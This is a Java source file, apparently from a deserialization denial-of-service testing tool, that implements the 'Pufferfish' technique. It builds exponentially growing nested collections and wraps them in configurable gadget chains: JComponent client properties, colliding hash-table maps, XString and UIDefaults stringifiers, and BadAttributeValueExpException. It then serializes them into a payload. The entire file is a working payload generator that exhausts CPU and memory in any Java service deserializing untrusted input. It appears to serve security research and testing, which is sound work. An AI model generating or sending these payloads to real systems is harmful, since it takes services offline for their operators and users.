package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Collections;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Pufferfish (Dietrich et al., ECOOP 2017) for java.io.ObjectInputStream.
 *
 * The graph is the one of SerialDOS: `depth` levels of `width` nodes, every node of a level
 * containing every node of the next level. Here the child-recursive method is toString(),
 * which returns a string that holds the text of every path, so the computation consumes
 * memory as well as time (it is resource-monotonic).
 *
 * A trampoline reaches the top node's toString() during deserialization. The known chains split
 * into two parts, exposed as two parameters so that their combinations are covered:
 *
 * - `trampoline`: the deserialization callback that invokes the comparison (or, for `badattribute`,
 *   the conversion directly). `jcomponent` compares by equals() without hashing; the hash tables
 *   compare two colliding maps and hash the top node first; `badattribute` converts directly.
 * - `stringifier`: how the comparison reaches toString(). `xstring` and `xstringforfsb` are objects
 *   whose equals() converts the other object; `uidefaults` is a map whose get() converts an absent
 *   key. `badattribute` ignores the stringifier.
 *
 * The classes follow the GadgetBuilder catalog of toString trampolines and equality trampolines.
 */
final class Pufferfish implements Technique {
    static final String[] NODES = {
        "arraydeque", "arraylist", "linkedlist", "vector", "copyonwritearraylist", "hashset", "linkedhashset"};
    static final String[] MARKERS = {"all", "needed"};

    static final String XSTRING = "com.sun.org.apache.xpath.internal.objects.XString";
    static final String XSTRINGFORFSB = "com.sun.org.apache.xpath.internal.objects.XStringForFSB";
    static final String TEXTMAP = "javax.swing.UIDefaults$TextAndMnemonicHashMap";

    /** The trampolines (deserialization triggers), in the order they are offered. */
    static final List<Trampoline> TRAMPOLINES = Arrays.asList(
            new JComponentTrampoline(),
            new MapTrampoline("hashmap"),
            new MapTrampoline("hashtable"),
            new MapTrampoline("concurrenthashmap"),
            new BadAttributeTrampoline());

    /** The stringifiers (how a comparison reaches toString), in the order they are offered. */
    static final List<Stringifier> STRINGIFIERS = Arrays.asList(
            new XStringStringifier("xstring", XSTRING),
            new XStringStringifier("xstringforfsb", XSTRINGFORFSB),
            new UIDefaultsStringifier());

    @Override
    public String id() {
        return "java/jdk/pufferfish";
    }

    @Override
    public String summary() {
        return "Nested collections whose toString() result grows exponentially with depth (memory and CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pufferfish/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("depth", 40, 1, 10000, "Number of levels of nodes"),
                Param.integer("width", 2, 2, 64, "Number of nodes per level; each contains all nodes of the next level"),
                Param.choice("node", "arraydeque", NODES, "Collection class of the nodes"),
                Param.choice("trampoline", "jcomponent", names(TRAMPOLINES),
                        "Deserialization callback that reaches the top node's toString(). " + describe(TRAMPOLINES)),
                Param.choice("stringifier", "xstring", names(STRINGIFIERS),
                        "How the comparison reaches toString() (ignored by badattribute). " + describe(STRINGIFIERS)),
                Param.choice("marker", "all", MARKERS,
                        "all: a string in every node but the first of each level; needed: only in nodes whose"
                                + " parents are sets, which would otherwise keep one of the equal nodes"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        long depth = (Long) params.get("depth");
        int width = ((Long) params.get("width")).intValue();
        String node = (String) params.get("node");
        Trampoline trampoline = find(TRAMPOLINES, (String) params.get("trampoline"));
        Stringifier stringifier = find(STRINGIFIERS, (String) params.get("stringifier"));
        boolean allMarkers = params.get("marker").equals("all");

        // The top node is the object whose toString() the trampoline reaches. It is built empty,
        // the trampoline is built around it, and the levels are added to it afterwards, so that
        // building the trampoline stays cheap.
        Collection top = newNode(node);
        // A trampoline that reaches toString() while it is written holds a placeholder in place of
        // the top node, and the stream writes the top node in its place (replaceObject below).
        final Collection placeholder = trampoline.placeholderAtWrite() ? newNode(node) : top;
        Object root = trampoline.build(placeholder, stringifier);

        List<Collection> parents = Collections.singletonList(top);
        for (long level = 0; level < depth; level++) {
            boolean hashedParent = SerialDos.isSetOrMap(node);
            List<Collection> nodes = new ArrayList<Collection>(width);
            for (int i = 0; i < width; i++) {
                Collection n = newNode(node);
                if (i > 0 && (allMarkers || hashedParent)) n.add(String.valueOf(i));
                nodes.add(n);
            }
            for (Collection parent : parents) parent.addAll(nodes);
            parents = nodes;
        }

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        final Collection replacement = top;
        ObjectOutputStream out = new ObjectOutputStream(bytes) {
            {
                enableReplaceObject(true);
            }

            @Override
            protected Object replaceObject(Object obj) {
                return obj == placeholder ? replacement : obj;
            }
        };
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }

    @SuppressWarnings("rawtypes")
    static Collection newNode(String kind) {
        if (kind.equals("arraydeque")) return new ArrayDeque();
        return SerialDos.newNode(kind);
    }

    // ---- helpers over the catalog lists -------------------------------------------------------

    static String[] names(List<? extends Named> items) {
        String[] out = new String[items.size()];
        for (int i = 0; i < out.length; i++) out[i] = items.get(i).name();
        return out;
    }

    static String describe(List<? extends Named> items) {
        StringBuilder b = new StringBuilder();
        for (Named n : items) {
            if (b.length() > 0) b.append("; ");
            b.append(n.name()).append(": ").append(n.describe());
        }
        return b.toString();
    }

    static <T extends Named> T find(List<T> items, String name) {
        for (T t : items) {
            if (t.name().equals(name)) return t;
        }
        throw new IllegalArgumentException(name);
    }

    interface Named {
        String name();

        String describe();
    }

    // ---- reflection helpers -------------------------------------------------------------------

    /** An XString of the java.xml module; the jar's manifest exports its package (Add-Exports). */
    static Object newXString() throws Exception {
        return Class.forName(XSTRING).getConstructor(String.class).newInstance("");
    }

    /**
     * An XStringForFSB with its string cache set directly. It has no constructor that takes a
     * string, so it is allocated without a constructor and its `m_strCache` field is set (the
     * manifest opens the java.xml package). Its equals() returns `str().equals(obj.toString())`.
     */
    static Object newXStringForFSB() throws Exception {
        Class<?> c = Class.forName(XSTRINGFORFSB);
        Object x = allocateWithoutConstructor(c);
        Field cache = c.getDeclaredField("m_strCache");
        cache.setAccessible(true);
        cache.set(x, "");
        return x;
    }

    /** A UIDefaults$TextAndMnemonicHashMap with one entry (the manifest opens the java.desktop package). */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Map newTextMap() throws Exception {
        Class<?> c = Class.forName(TEXTMAP);
        Constructor<?> ctor = c.getDeclaredConstructor();
        ctor.setAccessible(true);
        Map m = (Map) ctor.newInstance();
        m.put("x", "y");
        return m;
    }

    /** Allocate an instance without running a constructor, through the stable jdk.unsupported API. */
    static Object allocateWithoutConstructor(Class<?> c) throws Exception {
        Class<?> rf = Class.forName("sun.reflect.ReflectionFactory");
        Object factory = rf.getMethod("getReflectionFactory").invoke(null);
        Constructor<?> objectCtor = Object.class.getDeclaredConstructor();
        Constructor<?> ctor = (Constructor<?>) rf
                .getMethod("newConstructorForSerialization", Class.class, Constructor.class)
                .invoke(factory, c, objectCtor);
        return ctor.newInstance();
    }

    /**
     * Put two maps whose hash codes collide into a hash table, so that rebuilding it compares them
     * with equals(). The receiver of that comparison must be the map whose first value triggers the
     * chain to toString(). HashMap calls added.equals(existing), so the receiver is added second;
     * Hashtable and ConcurrentHashMap call existing.equals(added), so it is added first.
     */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Map collide(String kind, Map receiver, Map other) {
        Map table;
        if (kind.equals("hashmap")) table = new HashMap();
        else if (kind.equals("hashtable")) table = new Hashtable();
        else if (kind.equals("concurrenthashmap")) table = new ConcurrentHashMap();
        else throw new IllegalArgumentException(kind);
        boolean existingIsReceiver = !kind.equals("hashmap");
        table.put(existingIsReceiver ? receiver : other, "1");
        table.put(existingIsReceiver ? other : receiver, "2");
        return table;
    }

    // ---- stringifiers -------------------------------------------------------------------------

    /**
     * A way for a comparison to reach the top node's toString(). It returns the pair of objects the
     * trampoline compares: comparing `pair[0].equals(pair[1])` reaches the node's toString().
     */
    interface Stringifier extends Named {
        /** Whether reaching toString() hashes the node (so a child-recursive hashCode() runs SerialDOS). */
        boolean hashesNode();

        Object[] pair(Collection node) throws Exception;
    }

    /** `xstring` and `xstringforfsb`: an object whose equals() converts the other object to a string. */
    static final class XStringStringifier implements Stringifier {
        private final String kind;
        private final String className;

        XStringStringifier(String kind, String className) {
            this.kind = kind;
            this.className = className;
        }

        @Override
        public String name() {
            return kind;
        }

        @Override
        public String describe() {
            return "`" + className + "`.equals() calls the node's toString()";
        }

        @Override
        public boolean hashesNode() {
            return false;
        }

        @Override
        public Object[] pair(Collection node) throws Exception {
            Object comparer = className.equals(XSTRING) ? newXString() : newXStringForFSB();
            return new Object[] {comparer, node};
        }
    }

    /**
     * `uidefaults`: the node is a key in a plain map, compared against a TextAndMnemonicHashMap,
     * whose get() calls the key's toString() when the key is absent. The lookup hashes the node.
     */
    static final class UIDefaultsStringifier implements Stringifier {
        @Override
        public String name() {
            return "uidefaults";
        }

        @Override
        public String describe() {
            return "UIDefaults$TextAndMnemonicHashMap.get() stringifies the node as an absent key";
        }

        @Override
        public boolean hashesNode() {
            return true;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object[] pair(Collection node) throws Exception {
            Map mapWithNode = new HashMap();
            mapWithNode.put(node, "v");
            return new Object[] {mapWithNode, newTextMap()};
        }
    }

    // ---- trampolines --------------------------------------------------------------------------

    /** A deserialization trigger that reaches the top node's toString(), through a stringifier or directly. */
    interface Trampoline extends Named {
        /** Whether the trampoline reaches toString() while it is written, so the node needs a placeholder. */
        boolean placeholderAtWrite();

        /** Build the root object around the top node (or its placeholder). */
        Object build(Collection top, Stringifier stringifier) throws Exception;
    }

    /**
     * jcomponent: JComponent stores its client properties in a javax.swing.ArrayTable, which,
     * while it holds fewer than eight keys, compares a new key with the keys already present by
     * equals() alone, without hashing them. Two client properties are the pair, so no hash code is
     * computed by the table (though `uidefaults` hashes the node in its own get()). JComponent's
     * writeObject looks the properties up the same way, so the node is written through a placeholder.
     */
    static final class JComponentTrampoline implements Trampoline {
        @Override
        public String name() {
            return "jcomponent";
        }

        @Override
        public String describe() {
            return "ArrayTable.equals(), without hashing";
        }

        @Override
        public boolean placeholderAtWrite() {
            return true;
        }

        @Override
        public Object build(Collection top, Stringifier stringifier) throws Exception {
            Object[] pair = stringifier.pair(top);
            javax.swing.JPanel panel = new javax.swing.JPanel();
            panel.putClientProperty(pair[0], "1");
            panel.putClientProperty(pair[1], "2");
            return panel;
        }
    }

    /**
     * hashmap, hashtable, concurrenthashmap: the trampoline is a hash table that holds two maps
     * whose hash codes collide ("yy" and "zZ" have the same hash code), so rebuilding it compares
     * them with AbstractMap.equals. The comparison reaches the stringifier's pair. Rebuilding the
     * outer map hashes the two inner maps, whose hash codes include the top node's hash code, so a
     * node with a child-recursive hashCode() runs SerialDOS first; ArrayDeque avoids it.
     */
    static final class MapTrampoline implements Trampoline {
        private final String kind;

        MapTrampoline(String kind) {
            this.kind = kind;
        }

        @Override
        public String name() {
            return kind;
        }

        @Override
        public String describe() {
            return "two colliding maps compared by AbstractMap.equals; hashes the node first";
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object build(Collection top, Stringifier stringifier) throws Exception {
            Object[] pair = stringifier.pair(top);
            HashMap receiver = new HashMap();
            receiver.put("yy", pair[0]);
            receiver.put("zZ", pair[1]);
            HashMap other = new HashMap();
            other.put("yy", pair[1]);
            other.put("zZ", pair[0]);
            return collide(kind, receiver, other);
        }
    }

    /**
     * badattribute: BadAttributeValueExpException.readObject calls val.toString() on a non-string
     * val when no security manager is set, which reaches the top node's toString() directly, without
     * an equality test and without hashing the node. The public constructor converts its argument to
     * a string, so the top node is set into the val field after construction. JDK-8019292 replaced the
     * toString() call with an identity-hash string; on a runtime with that fix (Java 17 and later in
     * testing) val is declared as a String and this trampoline is a usage error.
     */
    static final class BadAttributeTrampoline implements Trampoline {
        @Override
        public String name() {
            return "badattribute";
        }

        @Override
        public String describe() {
            return "reaches toString() directly, only on a runtime without the JDK-8019292 fix (Java 8, 11)";
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        public Object build(Collection top, Stringifier stringifier) throws Exception {
            Class<?> c = Class.forName("javax.management.BadAttributeValueExpException");
            Field val = c.getDeclaredField("val");
            val.setAccessible(true);
            if (!val.getType().isAssignableFrom(top.getClass())) {
                throw new Main.Failure(Main.EXIT_USAGE,
                        "trampoline badattribute needs a runtime where BadAttributeValueExpException.val is"
                                + " Object (before the JDK-8019292 fix, such as Java 8 or 11); this runtime"
                                + " declares it as " + val.getType().getName());
            }
            Object exception = c.getConstructor(Object.class).newInstance((Object) null);
            val.set(exception, top);
            return exception;
        }
    }
}
